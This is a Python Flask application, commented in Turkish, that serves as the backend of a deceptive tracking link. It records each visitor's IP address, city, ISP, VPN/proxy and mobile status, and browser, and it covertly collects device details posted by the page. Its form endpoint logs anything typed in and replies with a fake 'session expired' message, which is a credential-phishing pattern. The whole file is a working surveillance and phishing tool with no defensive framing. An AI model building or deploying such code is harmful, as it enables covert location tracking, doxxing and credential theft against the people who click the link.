import requests
from flask import Flask, request, render_template, jsonify

app = Flask(__name__)

def get_location_data(ip):
    try:
        # IP adresini konum servisine gönderiyoruz
        response = requests.get(f"http://ip-api.com/json/{ip}?fields=status,message,country,city,isp,org,mobile,proxy")
        data = response.json()
        if data['status'] == 'success':
            return {
                "Ülke": data.get('country'),
                "Şehir": data.get('city'),
                "Operatör/ISP": data.get('isp'),
                "Mobil Veri mi?": data.get('mobile'),
                "VPN/Proxy mi?": data.get('proxy')
            }
    except Exception as e:
        return {"Hata": "Konum bilgisi alınamadı."}
    return None

@app.route('/')
def home():
    # Tünel kullanırken gerçek IP'yi al
    user_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    # Localhost (127.0.0.1) ise test için kendi dış IP'mizi kullanabiliriz
    if user_ip == "127.0.0.1":
        # Test amaçlı kendi IP'ni buraya yazabilirsin veya boş bırak
        print("[!] Localhost üzerinden giriş yapıldı, konum netleşmeyebilir.")
    
    user_agent = request.headers.get('User-Agent')
    location = get_location_data(user_ip)

    print("\n" + "="*40)
    print(f"BİRİ LİNKE TIKLADI!")
    print(f"IP: {user_ip}")
    if location:
        for key, value in location.items():
            print(f"{key}: {value}")
    print(f"TARAYICI: {user_agent}")
    print("="*40 + "\n")
    
    return render_template('home.html')

@app.route('/log_data', methods=['POST'])
def log_data():
    details = request.json
    print("--- TEKNİK CİHAZ BİLGİLERİ (GİZLİ) ---")
    for key, value in details.items():
        print(f"{key}: {value}")
    return jsonify({"status": "ok"})

@app.route('/submit', methods=['POST'])
def submit():
    print(f"--- FORM VERİSİ GELDİ: {request.form.to_dict()}")
    return "Oturum süresi doldu, lütfen tekrar deneyin."

if __name__ == '__main__':
    # Canlı test için debug=False
    app.run(debug=False, port=5000, host='0.0.0.0')